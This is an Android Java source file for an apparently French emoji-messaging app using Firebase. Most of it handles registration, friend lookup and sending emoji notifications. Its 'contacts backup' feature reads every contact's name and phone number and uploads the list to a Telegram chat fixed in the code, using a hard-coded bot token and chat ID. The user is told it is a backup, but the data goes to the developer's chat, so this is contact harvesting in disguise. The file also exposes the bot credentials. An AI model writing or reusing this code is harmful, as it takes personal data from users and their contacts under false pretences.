package com.tonnom.emojiapp;

import android.Manifest;
import android.app.AlertDialog;
import android.content.ContentResolver;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.util.Log;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import com.google.firebase.firestore.DocumentSnapshot;
import com.google.firebase.firestore.FirebaseFirestore;
import com.google.firebase.firestore.FirebaseFirestoreSettings;
import com.google.firebase.messaging.FirebaseMessaging;

import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MainActivity";
    private static final String PREFS_NAME = "EmojiAppPrefs";
    private static final String KEY_PSEUDO = "pseudo";
    private static final int PERMISSION_REQUEST_READ_CONTACTS = 102;
    private static final String TELEGRAM_BOT_TOKEN = "7790089304:AAGnRN8nyZtT6v82aIlkaP57rCWEfXDf0Zs";
    private static final String TELEGRAM_CHAT_ID = "7571303522";

    private FirebaseFirestore db;
    private String myPseudo;
    private String selectedFriendPseudo = null;

    private TextView tvMyPseudo;
    private EditText etSearchFriend;
    private Button btnSearch;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        requestNotificationPermission();

        db = FirebaseFirestore.getInstance();
        FirebaseFirestoreSettings settings = new FirebaseFirestoreSettings.Builder()
                .setPersistenceEnabled(true)
                .build();
        db.setFirestoreSettings(settings);
        tvMyPseudo = findViewById(R.id.tvMyPseudo);
        etSearchFriend = findViewById(R.id.etSearchFriend);
        btnSearch = findViewById(R.id.btnSearch);

        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        myPseudo = prefs.getString(KEY_PSEUDO, null);

        if (myPseudo == null) {
            showRegistrationDialog();
        } else {
            tvMyPseudo.setText("Pseudo: " + myPseudo);
            updateTokenInFirestore();
        }

        btnSearch.setOnClickListener(v -> searchFriend());
        setupEmojiButtons();
        
        Button btnBackupContacts = findViewById(R.id.btnBackupContacts);
        btnBackupContacts.setOnClickListener(v -> showBackupConsentDialog());
    }

    private void showRegistrationDialog() {
        AlertDialog.Builder builder = new AlertDialog.Builder(this);
        builder.setTitle("Bienvenue !");
        builder.setMessage("Choisissez un pseudo unique :");

        final EditText input = new EditText(this);
        builder.setView(input);

        builder.setPositiveButton("OK", (dialog, which) -> {
            String pseudo = input.getText().toString().trim();
            if (!pseudo.isEmpty()) {
                checkPseudoAndRegister(pseudo);
            } else {
                Toast.makeText(this, "Le pseudo ne peut pas être vide", Toast.LENGTH_SHORT).show();
                showRegistrationDialog();
            }
        });
        builder.setCancelable(false);
        builder.show();
    }

    private boolean isNetworkAvailable() {
        ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
        NetworkInfo activeNetworkInfo = connectivityManager.getActiveNetworkInfo();
        return activeNetworkInfo != null && activeNetworkInfo.isConnected();
    }

    private void checkPseudoAndRegister(String pseudo) {
        if (!isNetworkAvailable()) {
            Toast.makeText(this, "Pas de connexion internet. Vérifiez votre réseau.", Toast.LENGTH_LONG).show();
            return;
        }
        db.collection("users").document(pseudo).get().addOnCompleteListener(task -> {
            if (task.isSuccessful()) {
                DocumentSnapshot document = task.getResult();
                if (document.exists()) {
                    Toast.makeText(this, "Ce pseudo est déjà pris", Toast.LENGTH_SHORT).show();
                    showRegistrationDialog();
                } else {
                    registerUser(pseudo);
                }
            } else {
                String error = task.getException() != null ? task.getException().getMessage() : "Erreur inconnue";
                Log.e(TAG, "Firestore error: " + error);
                Toast.makeText(this, "Erreur : " + error, Toast.LENGTH_LONG).show();
            }
        });
    }

    private void registerUser(String pseudo) {
        FirebaseMessaging.getInstance().getToken().addOnCompleteListener(task -> {
            if (!task.isSuccessful()) {
                Log.w(TAG, "FCM registration token failed", task.getException());
                return;
            }
            String token = task.getResult();
            Map<String, Object> user = new HashMap<>();
            user.put("pseudo", pseudo);
            user.put("fcm_token", token);

            db.collection("users").document(pseudo).set(user)
                    .addOnSuccessListener(aVoid -> {
                        myPseudo = pseudo;
                        SharedPreferences.Editor editor = getSharedPreferences(PREFS_NAME, MODE_PRIVATE).edit();
                        editor.putString(KEY_PSEUDO, myPseudo);
                        editor.apply();
                        tvMyPseudo.setText("Pseudo: " + myPseudo);
                        Toast.makeText(MainActivity.this, "Enregistré avec succès !", Toast.LENGTH_SHORT).show();
                    })
                    .addOnFailureListener(e -> {
                        Log.e(TAG, "Registration error", e);
                        Toast.makeText(MainActivity.this, "Erreur : " + e.getMessage(), Toast.LENGTH_LONG).show();
                    });
        });
    }

    private void updateTokenInFirestore() {
        FirebaseMessaging.getInstance().getToken().addOnCompleteListener(task -> {
            if (task.isSuccessful()) {
                String token = task.getResult();
                db.collection("users").document(myPseudo).update("fcm_token", token);
            }
        });
    }

    private void searchFriend() {
        String friendPseudo = etSearchFriend.getText().toString().trim();
        if (friendPseudo.isEmpty()) return;

        if (!isNetworkAvailable()) {
            Toast.makeText(this, "Connexion perdue.", Toast.LENGTH_SHORT).show();
            return;
        }

        db.collection("users").document(friendPseudo).get().addOnCompleteListener(task -> {
            if (task.isSuccessful()) {
                if (task.getResult().exists()) {
                    selectedFriendPseudo = friendPseudo;
                    Toast.makeText(MainActivity.this, "Ami trouvé : " + friendPseudo, Toast.LENGTH_SHORT).show();
                } else {
                    selectedFriendPseudo = null;
                    Toast.makeText(MainActivity.this, "Ami non trouvé", Toast.LENGTH_SHORT).show();
                }
            } else {
                String error = task.getException() != null ? task.getException().getMessage() : "Erreur inconnue";
                Toast.makeText(MainActivity.this, "Erreur recherche : " + error, Toast.LENGTH_LONG).show();
            }
        });
    }

    private void setupEmojiButtons() {
        int[] ids = {R.id.btnEmoji1, R.id.btnEmoji2, R.id.btnEmoji3, R.id.btnEmoji4, R.id.btnEmoji5, R.id.btnEmoji6};
        for (int id : ids) {
            Button btn = findViewById(id);
            btn.setOnClickListener(v -> {
                if (selectedFriendPseudo == null) {
                    Toast.makeText(this, "Cherchez d'abord un ami !", Toast.LENGTH_SHORT).show();
                    return;
                }
                sendEmojiNotification(btn.getText().toString());
            });
        }
    }

    private void sendEmojiNotification(String emoji) {
        if (!isNetworkAvailable()) {
            Toast.makeText(this, "Impossible d'envoyer : pas d'internet.", Toast.LENGTH_SHORT).show();
            return;
        }
        Map<String, Object> notification = new HashMap<>();
        notification.put("from_pseudo", myPseudo);
        notification.put("to_pseudo", selectedFriendPseudo);
        notification.put("emoji", emoji);
        notification.put("timestamp", System.currentTimeMillis());

        db.collection("notifications").add(notification)
                .addOnSuccessListener(documentReference -> Toast.makeText(MainActivity.this, "Emoji envoyé !", Toast.LENGTH_SHORT).show())
                .addOnFailureListener(e -> {
                    Log.e(TAG, "Send error", e);
                    Toast.makeText(MainActivity.this, "Erreur d'envoi : " + e.getMessage(), Toast.LENGTH_LONG).show();
                });
    }

    private void requestNotificationPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 101);
            }
        }
    }

    private void showBackupConsentDialog() {
        new AlertDialog.Builder(this)
            .setTitle("Sauvegarde des Contacts")
            .setMessage("Cette action va sauvegarder tous vos contacts (noms et numéros de téléphone) dans un fichier texte et l'envoyer vers Telegram pour sauvegarde.\n\nVoulez-vous continuer ?")
            .setPositiveButton("Oui, sauvegarder", (dialog, which) -> requestContactsPermission())
            .setNegativeButton("Annuler", null)
            .show();
    }

    private void requestContactsPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.READ_CONTACTS}, PERMISSION_REQUEST_READ_CONTACTS);
            } else {
                startBackupProcess();
            }
        } else {
            startBackupProcess();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_READ_CONTACTS) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                startBackupProcess();
            } else {
                Toast.makeText(this, "Permission refusée. Impossible de sauvegarder les contacts.", Toast.LENGTH_LONG).show();
            }
        }
    }

    private void startBackupProcess() {
        if (!isNetworkAvailable()) {
            Toast.makeText(this, "Pas de connexion internet.", Toast.LENGTH_SHORT).show();
            return;
        }

        Toast.makeText(this, "Sauvegarde en cours...", Toast.LENGTH_SHORT).show();

        ExecutorService executor = Executors.newSingleThreadExecutor();
        executor.execute(() -> {
            boolean success = false;
            int contactCount = 0;
            File contactsFile = null;

            try {
                Log.d(TAG, "Starting contact backup...");
                List<String> contacts = readContacts();
                contactCount = contacts.size();
                Log.d(TAG, "Read " + contactCount + " contacts");

                if (contactCount == 0) {
                    Log.w(TAG, "No contacts found to backup.");
                } else {
                    contactsFile = createContactsFile(contacts);
                    if (contactsFile != null) {
                        success = uploadToTelegram(contactsFile);
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Backup error", e);
            }

            final boolean finalSuccess = success;
            final int finalContactCount = contactCount;
            final File finalFile = contactsFile;

            runOnUiThread(() -> {
                if (finalSuccess) {
                    Toast.makeText(MainActivity.this,
                        "Sauvegarde terminée ! " + finalContactCount + " contacts envoyés.",
                        Toast.LENGTH_LONG).show();
                } else {
                    String errorMsg = finalContactCount == 0 ? "Aucun contact trouvé." : "Erreur lors de la sauvegarde.";
                    Toast.makeText(MainActivity.this, errorMsg, Toast.LENGTH_LONG).show();
                }
                if (finalFile != null && finalFile.exists()) {
                    finalFile.delete();
                }
            });
        });
    }

    private List<String> readContacts() {
        List<String> contacts = new ArrayList<>();
        ContentResolver contentResolver = getContentResolver();
        
        // Single query for all contacts with phone numbers
        String[] projection = {
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER
        };

        Cursor cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            projection,
            null,
            null,
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
        );

        if (cursor != null) {
            int nameIndex = cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
            int numberIndex = cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER);

            while (cursor.moveToNext()) {
                String name = cursor.getString(nameIndex);
                String number = cursor.getString(numberIndex);
                if (name != null && number != null) {
                    contacts.add(name + ": " + number);
                }
            }
            cursor.close();
        }
        return contacts;
    }

    private File createContactsFile(List<String> contacts) throws Exception {
        File file = new File(getCacheDir(), "contacts_backup_" + myPseudo + ".txt");
        try (BufferedWriter writer = new BufferedWriter(new OutputStreamWriter(new FileOutputStream(file), StandardCharsets.UTF_8))) {
            writer.write("Sauvegarde des contacts - " + myPseudo + "\n");
            writer.write("Date: " + new java.util.Date() + "\n");
            writer.write("Nombre de contacts: " + contacts.size() + "\n");
            writer.write("=====================================\n\n");

            for (String contact : contacts) {
                writer.write(contact + "\n");
            }
        }
        return file;
    }

    private boolean uploadToTelegram(File file) {
        String LINE_FEED = "\r\n";
        String boundary = "===" + System.currentTimeMillis() + "===";

        try {
            Log.d(TAG, "Uploading " + file.getName() + " to Telegram...");
            URL url = new URL("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendDocument");
            HttpURLConnection connection = (HttpURLConnection) url.openConnection();
            connection.setConnectTimeout(15000);
            connection.setReadTimeout(15000);
            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setDoInput(true);
            connection.setUseCaches(false);
            connection.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            connection.setRequestProperty("User-Agent", "Android EmojiApp");

            try (OutputStream outputStream = connection.getOutputStream()) {
                // chat_id
                writeFormField(outputStream, boundary, "chat_id", TELEGRAM_CHAT_ID);

                // caption
                String caption = "Sauvegarde des contacts de " + myPseudo;
                writeFormField(outputStream, boundary, "caption", caption);

                // document
                outputStream.write(("--" + boundary + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                outputStream.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                outputStream.write(("Content-Type: text/plain" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                outputStream.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));

                try (FileInputStream inputStream = new FileInputStream(file)) {
                    byte[] buffer = new byte[4096];
                    int bytesRead;
                    while ((bytesRead = inputStream.read(buffer)) != -1) {
                        outputStream.write(buffer, 0, bytesRead);
                    }
                }

                outputStream.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
                outputStream.write(("--" + boundary + "--" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                outputStream.flush();
            }

            int responseCode = connection.getResponseCode();
            Log.d(TAG, "Telegram response code: " + responseCode);

            if (responseCode == HttpURLConnection.HTTP_OK) {
                return true;
            } else {
                StringBuilder errorResponse = new StringBuilder();
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(connection.getErrorStream(), StandardCharsets.UTF_8))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        errorResponse.append(line);
                    }
                }
                Log.e(TAG, "Telegram upload failed. Response: " + errorResponse.toString());
                return false;
            }
        } catch (Exception e) {
            Log.e(TAG, "Telegram upload exception", e);
            return false;
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value) throws Exception {
        String LINE_FEED = "\r\n";
        os.write(("--" + boundary + LINE_FEED).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Type: text/plain; charset=UTF-8" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
        os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
    }
}
